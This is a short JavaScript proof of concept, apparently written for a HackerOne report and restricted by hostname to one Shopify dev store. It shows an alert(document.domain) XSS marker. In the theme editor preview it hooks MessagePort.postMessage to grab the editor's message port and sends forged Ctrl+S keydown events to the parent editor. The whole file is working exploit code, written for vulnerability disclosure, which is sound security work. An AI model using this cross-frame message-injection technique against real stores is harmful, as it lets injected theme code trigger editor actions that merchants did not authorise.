// Security test on our own Shopify dev store xenoids-sh4-c only (HackerOne: xenoids).
// Live page: shows alert(document.domain). Theme editor preview: sends one Save key press to the editor every 3 seconds.
(function () {
  if (window.zq6264) return;
  window.zq6264 = 1;
  if (!/^xenoids-sh4-c\./.test(location.hostname)) return;
  if (window.top === window) { alert(document.domain); return; }
  var port = null, orig = MessagePort.prototype.postMessage, n = 0;
  MessagePort.prototype.postMessage = function (m) {
    if (m && /^StorefrontEvent::/.test(m.type || '')) port = this;
    return orig.apply(this, arguments);
  };
  var t = setInterval(function () {
    if (++n > 15) return clearInterval(t);
    window.dispatchEvent(new Event('scroll'));
    document.dispatchEvent(new Event('scroll'));
    if (port) orig.call(port, { type: 'StorefrontEvent::UserInteractionEvent', payload: { type: 'keydown',
      event: { key: 's', code: 'KeyS', keyCode: 83, ctrlKey: true, bubbles: true, cancelable: true } } });
  }, 3000);
})();
